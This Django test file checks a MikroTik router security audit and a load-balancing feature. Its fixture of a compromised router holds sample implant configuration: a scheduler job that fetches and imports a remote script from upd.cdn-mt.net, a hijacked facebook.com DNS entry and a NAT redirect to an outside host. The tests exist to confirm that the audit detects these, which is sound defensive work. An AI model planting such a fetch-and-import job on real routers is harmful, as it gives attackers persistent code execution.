"""Router security check (findings, fixes, undo, RouterOS advisories) and load balancing set up from the box."""
from unittest import mock

from django.contrib.auth import get_user_model
from django.core.cache import cache
from django.http import QueryDict
from django.test import TestCase

from apps.core.models import Module
from apps.core.modules import invalidate
from apps.mikrotik.models import MikroTik, RouterChange
from apps.mikrotik.services import audit, balance, routeros
from apps.mikrotik.services.routeros import RouterError

from .test_mikrotik import _ctx
from .test_mikrotik_shield import Conn, Res


class PingConn(Conn):
    """Answers /ping from db['ping'] (a function address → ok), like a router with or without internet."""

    def get_resource(self, path):
        return PingRes(self.db, path)


class PingRes(Res):
    def call(self, cmd, args=None):
        if cmd == "ping":
            self.db.setdefault("pings", []).append(dict(args or {}))
            ok = self.db.get("ping", lambda a, t: True)(args.get("address"), args.get("routing-table"))
            return [{"seq": str(i), "host": args.get("address"), "time": "12ms" if ok else "", "status": "" if ok else "timeout",
                     "sent": str(i + 1), "received": str(i + 1 if ok else 0)} for i in range(int(args.get("count", 1)))]
        return super().call(cmd, args)

    def add(self, **kw):
        super().add(**kw)


def hacked_router():
    return {
        "/system/resource": [{"version": "7.18.2 (stable)", "board-name": "hAP ac2"}],
        "/system/identity": [{"name": "EdgeShop"}],
        "/user": [{"id": "*u1", "name": "admin", "group": "full", "disabled": "false"},
                  {"id": "*u2", "name": "easyhotspot", "group": "full", "disabled": "false"},
                  {"id": "*u3", "name": "service", "group": "full", "disabled": "false", "last-logged-in": "dec/01 03:12"}],
        "/user/settings": [{"minimum-password-length": "0"}],
        "/ip/service": [{"id": f"*s{i}", "name": n, "disabled": "false", "address": ""}
                        for i, n in enumerate(["telnet", "ftp", "www", "ssh", "www-ssl", "api", "winbox", "api-ssl"])],
        "/ip/socks": [{"enabled": "true", "port": "4153"}],
        "/ip/proxy": [{"enabled": "false"}],
        "/ip/upnp": [{"enabled": "true"}],
        "/ip/dns": [{"allow-remote-requests": "true"}],
        "/ip/dns/static": [{"id": "*d1", "name": "www.facebook.com", "address": "91.243.44.12", "disabled": "false"},
                           {"id": "*d2", "name": "router.lan", "address": "192.168.88.1", "disabled": "false"}],
        "/snmp": [{"enabled": "true"}],
        "/snmp/community": [{"id": "*c1", "name": "public", "addresses": "::/0"}],
        "/tool/mac-server": [{"allowed-interface-list": "all"}],
        "/tool/mac-server/mac-winbox": [{"allowed-interface-list": "all"}],
        "/ip/neighbor/discovery-settings": [{"discover-interface-list": "all"}],
        "/tool/bandwidth-server": [{"enabled": "true"}],
        "/tool/romon": [{"enabled": "false"}],
        "/ip/ssh": [{"strong-crypto": "false"}],
        "/ip/settings": [{"rp-filter": "no"}],
        "/system/scheduler": [{"id": "*k1", "name": "upd113", "disabled": "false",
                               "on-event": "/tool fetch url=http://upd.cdn-mt.net/s.rsc dst-path=s.rsc; /import s.rsc"},
                              {"id": "*k2", "name": "backup", "disabled": "false", "on-event": "/system backup save name=nightly"},
                              {"id": "*k3", "name": "ehs-watch", "disabled": "false", "comment": "EasyHotSpot",
                               "on-event": "/tool fetch url=http://192.168.88.5/x"}],
        "/system/script": [],
        "/ip/firewall/filter": [{"id": "*f1", "chain": "input", "action": "accept", "connection-state": "established"},
                                {"id": "*f2", "chain": "forward", "action": "accept"}],
        "/ip/firewall/nat": [{"id": "*n1", "chain": "dstnat", "action": "dst-nat", "protocol": "tcp", "dst-port": "80",
                              "in-interface": "bridge", "to-addresses": "185.199.1.9", "disabled": "false"},
                             {"id": "*n2", "chain": "dstnat", "action": "dst-nat", "in-interface": "ether1",
                              "dst-port": "8080", "to-addresses": "192.168.88.10", "disabled": "false"}],
        "/ip/address": [{"id": "*a1", "address": "192.168.88.1/24", "interface": "bridge"},
                        {"id": "*a2", "address": "41.223.12.9/24", "interface": "ether1"}],
        "/ip/route": [{"id": "*r1", "dst-address": "0.0.0.0/0", "gateway": "41.223.12.1", "immediate-gw": "41.223.12.1%ether1",
                       "active": "true"}],
        "/interface/list": [{"name": "LAN"}, {"name": "WAN"}],
        "/interface/list/member": [],
        "/ip/cloud": [{"ddns-enabled": "false"}],
        "/system/package": [], "/system/routerboard": [],
    }


class Base(TestCase):
    def setUp(self):
        cache.clear()
        Module.objects.update_or_create(key="mikrotik", defaults={"enabled": True})
        invalidate()
        self.mt = MikroTik.objects.create(name="EdgeShop", host="192.168.88.1", username="easyhotspot", password="pw",
                                          box_address="192.168.88.5", version="7.18.2", wan_interface="ether1")
        self.db = hacked_router()
        p = lambda mt, timeout=8: _ctx(PingConn(self.db)) if getattr(mt, "username", "") != "admin" \
            else self._admin_login()                                        # noqa: E731
        for m in (audit, balance, routeros):
            x = mock.patch.object(m, "api", p)
            x.start()
            self.addCleanup(x.stop)

    def _admin_login(self):
        if self.db.get("admin_empty"):
            return _ctx(PingConn(self.db))
        raise RouterError("The router refused the user name or password.")


class AdvisoryTests(TestCase):
    def test_versions_and_branches(self):
        self.assertEqual(audit.version("7.16.1 (stable)"), (7, 16, 1))
        self.assertEqual(audit.version("6.49"), (6, 49, 0))
        fixes = ["6.49.21", "7.23.4", "7.24.2"]
        self.assertFalse(audit.fixed_in((7, 24, 1), fixes))
        self.assertTrue(audit.fixed_in((7, 24, 2), fixes))
        self.assertTrue(audit.fixed_in((7, 23, 5), fixes))          # long-term branch, fixed there
        self.assertFalse(audit.fixed_in((7, 22, 9), fixes))         # a branch that never got the fix
        self.assertTrue(audit.fixed_in((7, 25, 0), fixes))
        self.assertFalse(audit.fixed_in((6, 48, 6), fixes))
        self.assertTrue(audit.fixed_in((6, 49, 22), fixes))

    def test_advisories_for_versions(self):
        ids = lambda v: {a["id"] for a in audit.affecting(audit.version(v))}  # noqa: E731
        self.assertIn("CVE-2018-14847", ids("6.40.4"))
        self.assertNotIn("CVE-2018-14847", ids("6.42.1"))
        self.assertIn("CVE-2026-67279", ids("6.49.20"))
        self.assertNotIn("CVE-2026-67281", ids("6.49.20"))          # WebFig file read: RouterOS 7.20+ only
        self.assertIn("CVE-2026-67281", ids("7.21.1"))
        self.assertNotIn("CVE-2026-67281", ids("7.18.2"))
        self.assertIn("CVE-2026-84411", ids("7.23.7"))
        self.assertNotIn("CVE-2026-84411", ids("7.23.8"))
        self.assertEqual(ids("7.25.1"), set())
        self.assertEqual(audit.upgrade_to((6, 49, 2), audit.affecting((6, 49, 2))), "6.49.23")


class CheckTests(Base):
    def test_finds_what_an_attacker_would(self):
        r = audit.check(self.mt)
        keys = {f["key"]: f for f in r["findings"]}
        for k in ("firewall_open", "routeros_version", "admin_user", "other_full_users", "password_policy", "svc_telnet",
                  "svc_winbox", "svc_ssh", "svc_api", "mac_telnet", "mac_winbox", "discovery", "dns_open", "socks_on",
                  "upnp_on", "snmp_public", "btest_on", "ssh_crypto", "rp_filter", "scheduler:upd113", "dns_static:*d1",
                  "nat:*n1"):
            self.assertIn(k, keys, k)
        self.assertNotIn("scheduler:backup", keys)                  # a backup is not suspicious
        self.assertNotIn("scheduler:ehs-watch", keys)               # ours
        self.assertNotIn("dns_static:*d2", keys)                    # a local name
        self.assertNotIn("nat:*n2", keys)                           # an ordinary port forward
        self.assertEqual(r["grade"], "F")
        self.assertEqual(keys["socks_on"]["level"], "critical")
        self.assertEqual(keys["routeros_version"]["level"], "critical")       # SSH/WebFig open to the internet
        self.assertIn("CVE-2026-84411", keys["routeros_version"]["detail"])
        self.assertIn("reachable from the internet", keys["routeros_version"]["detail"])
        # restrictions always let this box in, so a fix can't cut the box off
        self.assertIn("192.168.88.5/32", keys["svc_api"]["ops"][0]["args"]["address"])
        self.assertEqual(keys["svc_telnet"]["cli"], ["/ip service set [find name=telnet] disabled=yes"])
        self.assertTrue(keys["svc_telnet"]["safe"])
        self.assertFalse(keys["scheduler:upd113"]["safe"])
        self.assertFalse(keys["routeros_version"]["safe"])
        self.assertEqual(MikroTik.objects.get().security["grade"], "F")

    def test_default_password_is_tried_once(self):
        self.db["admin_empty"] = True
        keys = {f["key"]: f for f in audit.check(self.mt)["findings"]}
        self.assertEqual(keys["admin_no_password"]["level"], "critical")
        self.assertEqual(keys["admin_no_password"]["inputs"][0]["name"], "password")
        with self.assertRaises(RouterError):
            audit.fix(self.mt, "admin_no_password", values={"password": "short"})
        audit.fix(self.mt, "admin_no_password", values={"password": "a-long-new-pass"})
        self.assertEqual(self.db["/user"][0]["password"], "a-long-new-pass")
        ch = RouterChange.objects.get(key="admin_no_password")
        self.assertEqual((ch.ops, ch.undo_ops), ([], []))          # the password is never stored, never "undone"

    def test_fix_safe_and_undo(self):
        with mock.patch("apps.mikrotik.services.protect.apply", return_value=(12, [])):
            done, failed = audit.fix_safe(self.mt, by="tester")
        self.assertEqual(failed, [])
        self.assertIn("Telnet is on", done)
        svc = {s["name"]: s for s in self.db["/ip/service"]}
        self.assertEqual(svc["telnet"]["disabled"], "yes")
        self.assertEqual(svc["winbox"]["address"], "192.168.88.5/32,192.168.88.0/24")
        self.assertEqual(self.db["/ip/socks"][0]["enabled"], "no")
        self.assertEqual(self.db["/tool/mac-server"][0]["allowed-interface-list"], "LAN")
        drops = [r for r in self.db["/ip/firewall/filter"] if (r.get("comment") or "").startswith("EHS Secure")]
        self.assertEqual({r["protocol"] for r in drops}, {"udp", "tcp"})
        self.assertEqual(self.db["/system/scheduler"][0]["disabled"], "false")     # not "safe": left for a person
        self.assertTrue(MikroTik.objects.get().shield_on)                           # the protection pack went on
        # undo one: the router is back as it was
        ch = RouterChange.objects.get(key="socks_on")
        audit.undo(ch, by="tester")
        self.assertEqual(self.db["/ip/socks"][0]["enabled"], "yes")
        ch = RouterChange.objects.get(key="dns_open")
        audit.undo(ch)
        self.assertFalse([r for r in self.db["/ip/firewall/filter"] if (r.get("comment") or "").startswith("EHS Secure")])
        with self.assertRaises(RouterError):
            audit.undo(ch)

    def test_compromise_fix_and_firewall_pack(self):
        audit.fix(self.mt, "scheduler:upd113")
        self.assertEqual(self.db["/system/scheduler"][0]["disabled"], "yes")
        with mock.patch("apps.mikrotik.services.protect.apply", return_value=(12, [])) as pack:
            audit.fix(self.mt, "firewall_open")
        pack.assert_called_once()
        self.assertTrue(MikroTik.objects.get().shield_on)
        with self.assertRaises(RouterError):
            audit.fix(self.mt, "no-such-finding")

    def test_pages(self):
        u = get_user_model().objects.create_superuser("boss", "b@x.gm", "pw")
        self.client.force_login(u)
        r = self.client.get(f"/mikrotik/{self.mt.pk}/security/?run=1")
        self.assertContains(r, "SOCKS proxy is on")
        self.assertContains(r, "Fix all safe ones")
        self.assertContains(r, "/ip service set [find name=telnet] disabled=yes")
        self.client.post(f"/mikrotik/{self.mt.pk}/security/", {"action": "fix", "key": "upnp_on"})
        self.assertEqual(self.db["/ip/upnp"][0]["enabled"], "no")
        ch = RouterChange.objects.get(key="upnp_on")
        self.assertContains(self.client.get(f"/mikrotik/{self.mt.pk}/security/"), "Undo")
        self.client.post(f"/mikrotik/{self.mt.pk}/security/", {"action": "undo", "change": ch.pk})
        self.assertEqual(self.db["/ip/upnp"][0]["enabled"], "yes")
        self.assertEqual(self.client.get(f"/mikrotik/{self.mt.pk}/security/?format=json").json()["grade"], "F")


def two_lines():
    return {
        "/system/resource": [{"version": "7.16.1 (stable)"}],
        "/ip/dhcp-client": [{"id": "*d1", "interface": "ether1", "status": "bound", "gateway": "41.223.12.1",
                             "address": "41.223.12.9/24", "add-default-route": "yes", "default-route-distance": "1"}],
        "/interface/pppoe-client": [{"id": "*p1", "name": "pppoe-4g", "running": "true", "add-default-route": "yes",
                                     "default-route-distance": "1"}],
        "/ip/route": [{"id": "*r1", "dst-address": "0.0.0.0/0", "gateway": "41.223.12.1", "dynamic": "true", "active": "true"}],
        "/ip/address": [{"address": "192.168.88.1/24", "interface": "bridge"}, {"address": "41.223.12.9/24", "interface": "ether1"},
                        {"address": "100.70.1.2/32", "interface": "pppoe-4g"}],
        "/interface": [{"name": "ether1"}, {"name": "pppoe-4g"}, {"name": "bridge"}],
        "/interface/list": [], "/interface/list/member": [], "/routing/table": [],
        "/ip/firewall/mangle": [{"id": "*m0", "chain": "prerouting", "action": "accept", "comment": "mine"}],
        "/ip/firewall/nat": [{"id": "*n0", "chain": "srcnat", "action": "masquerade", "comment": "defconf"}],
        "/ip/firewall/address-list": [],
    }


class BalanceTests(Base):
    def setUp(self):
        super().setUp()
        self.db.clear()
        self.db.update(two_lines())

    def form(self, **kw):
        q = QueryDict(mutable=True)
        q.setlist("wan", kw.pop("wan", ["ether1", "pppoe-4g"]))
        for k, v in {"method": "pcc", "weight_ether1": "2", "weight_pppoe-4g": "1", **kw}.items():
            q[k] = v
        return q

    def test_detect_and_plan(self):
        info = balance.detect(self.mt)
        self.assertEqual([(w["iface"], w["kind"], w["gw"]) for w in info["wans"]],
                         [("ether1", "dhcp", "41.223.12.1"), ("pppoe-4g", "pppoe", "pppoe-4g")])
        cfg = balance.config_from(self.form(), info)
        self.assertEqual([w["check"] for w in cfg["wans"]], ["1.0.0.1", "8.8.4.4"])
        rows = balance.plan(cfg, info)
        self.assertTrue(all(a["comment"].startswith("EHS Balance") for _, a in rows))
        pcc = [a["per-connection-classifier"] for p, a in rows if "per-connection-classifier" in a]
        self.assertEqual(pcc, ["both-addresses:3/0", "both-addresses:3/1", "both-addresses:3/2"])
        self.assertIn(("/routing/table", "ehs-ether1"), [(p, a.get("name")) for p, a in rows])
        self.assertIn({"dst-address": "0.0.0.0/0", "gateway": "pppoe-4g", "check-gateway": "ping", "routing-table": "ehs-pppoe-4g",
                       "comment": "EHS Balance: out pppoe-4g"}, [a for p, a in rows if p == "/ip/route"])
        v6 = balance.plan(cfg, {**info, "major": 6})
        self.assertFalse([1 for p, _ in v6 if p == "/routing/table"])
        self.assertTrue([1 for p, a in v6 if a.get("routing-mark") == "ehs-ether1"])
        fo = balance.plan(balance.config_from(self.form(method="failover"), info), info)
        defaults = [(a["gateway"], a["distance"]) for p, a in fo if p == "/ip/route" and a["dst-address"] == "0.0.0.0/0"]
        self.assertEqual(defaults, [("1.0.0.1", "1"), ("8.8.4.4", "2")])      # recursive: watched through each line
        self.assertFalse([1 for p, _ in fo if p == "/ip/firewall/mangle"])
        with self.assertRaises(RouterError):
            balance.config_from(self.form(wan=["ether1"]), info)
        with self.assertRaises(RouterError):
            balance.config_from(self.form(**{"check_ether1": "not-an-ip"}), info)

    def test_apply_test_status_remove(self):
        info = balance.detect(self.mt)
        rep = balance.apply(self.mt, balance.config_from(self.form(), info), by="boss", settle=0)
        self.assertTrue(rep["ok"])
        ours = lambda p: [r for r in self.db.get(p, []) if (r.get("comment") or "").startswith("EHS Balance")]  # noqa
        self.assertEqual(len(ours("/ip/firewall/mangle")), 10)
        self.assertEqual(self.db["/ip/dhcp-client"][0]["default-route-distance"], "30")     # behind ours, still there
        self.assertEqual(self.db["/interface/pppoe-client"][0]["default-route-distance"], "30")
        self.assertIn({"address": "1.0.0.1", "count": "3", "routing-table": "ehs-ether1"}, self.db["pings"])
        mt = MikroTik.objects.get()
        self.assertEqual(mt.balance["distances"], {"ether1": "1", "pppoe-4g": "1"})
        self.assertEqual(RouterChange.objects.get(key="balance").by, "boss")
        # applying again replaces ours (never doubles it) and keeps the original distances
        balance.apply(mt, balance.config_from(self.form(method="failover"), info), settle=0)
        self.assertEqual(len(ours("/ip/firewall/mangle")), 0)
        self.assertEqual(MikroTik.objects.get().balance["distances"], {"ether1": "1", "pppoe-4g": "1"})
        st = balance.status(MikroTik.objects.get())
        self.assertEqual([l["iface"] for l in st["lines"]], ["ether1", "pppoe-4g"])
        self.assertTrue(all(l["up"] for l in st["lines"]))
        t = balance.test_line(MikroTik.objects.get(), "ether1", seconds=0)
        self.assertTrue(t["ok"])
        self.assertFalse([r for r in ours("/ip/route") if r.get("disabled") == "yes"])  # back on after the test
        balance.remove(MikroTik.objects.get())
        for p in balance.PATHS:
            self.assertEqual(ours(p), [], p)
        self.assertEqual(self.db["/ip/firewall/mangle"], [{"id": "*m0", "chain": "prerouting", "action": "accept", "comment": "mine"}])
        self.assertEqual(self.db["/ip/dhcp-client"][0]["default-route-distance"], "1")
        self.assertEqual(MikroTik.objects.get().balance, {})

    def test_rolls_back_when_the_internet_is_lost(self):
        info = balance.detect(self.mt)
        state = {"applied": False}
        orig_add = PingRes.add

        def add(res, **kw):
            state["applied"] = True
            return orig_add(res, **kw)

        self.db["ping"] = lambda addr, table: not state["applied"]
        with mock.patch.object(PingRes, "add", add):
            with self.assertRaises(RouterError) as e:
                balance.apply(self.mt, balance.config_from(self.form(), info), settle=0)
        self.assertIn("took it off again", str(e.exception))
        for p in balance.PATHS:
            self.assertFalse([r for r in self.db.get(p, []) if (r.get("comment") or "").startswith("EHS Balance")], p)
        self.assertEqual(self.db["/ip/dhcp-client"][0]["default-route-distance"], "1")
        self.assertEqual(MikroTik.objects.get().balance, {})

    def test_follows_a_new_dhcp_gateway(self):
        info = balance.detect(self.mt)
        balance.apply(self.mt, balance.config_from(self.form(), info), settle=0)
        self.db["/ip/dhcp-client"][0]["gateway"] = "41.223.99.1"
        moved = balance.follow(MikroTik.objects.get())
        self.assertEqual(moved, [("ether1", "41.223.12.1", "41.223.99.1")])
        gws = {r["comment"]: r["gateway"] for r in self.db["/ip/route"] if (r.get("comment") or "").startswith("EHS Balance")}
        self.assertEqual(gws["EHS Balance: out ether1"], "41.223.99.1")
        self.assertEqual(gws["EHS Balance: watch ether1 through 1.0.0.1"], "41.223.99.1")
        self.assertEqual(balance.follow(MikroTik.objects.get()), [])

    def test_page(self):
        u = get_user_model().objects.create_superuser("boss", "b@x.gm", "pw")
        self.client.force_login(u)
        r = self.client.get(f"/mikrotik/{self.mt.pk}/balance/")
        self.assertContains(r, "Share across the lines")
        self.assertContains(r, "pppoe-4g")
        q = self.form()
        q["action"] = "preview"
        d = self.client.post(f"/mikrotik/{self.mt.pk}/balance/", dict(q.lists())).json()
        self.assertNotIn("error", d, d)
        self.assertTrue(any("per-connection-classifier=both-addresses:3/2" in x for x in d["cli"]))
        q["action"] = "apply"
        with mock.patch("apps.mikrotik.services.balance.time.sleep"):
            self.client.post(f"/mikrotik/{self.mt.pk}/balance/", dict(q.lists()))
        self.assertEqual(MikroTik.objects.get().balance["method"], "pcc")
        self.assertEqual(self.client.get(f"/mikrotik/{self.mt.pk}/balance/?live=1").json()["on"], True)
        self.client.post(f"/mikrotik/{self.mt.pk}/balance/", {"action": "remove"})
        self.assertEqual(MikroTik.objects.get().balance, {})
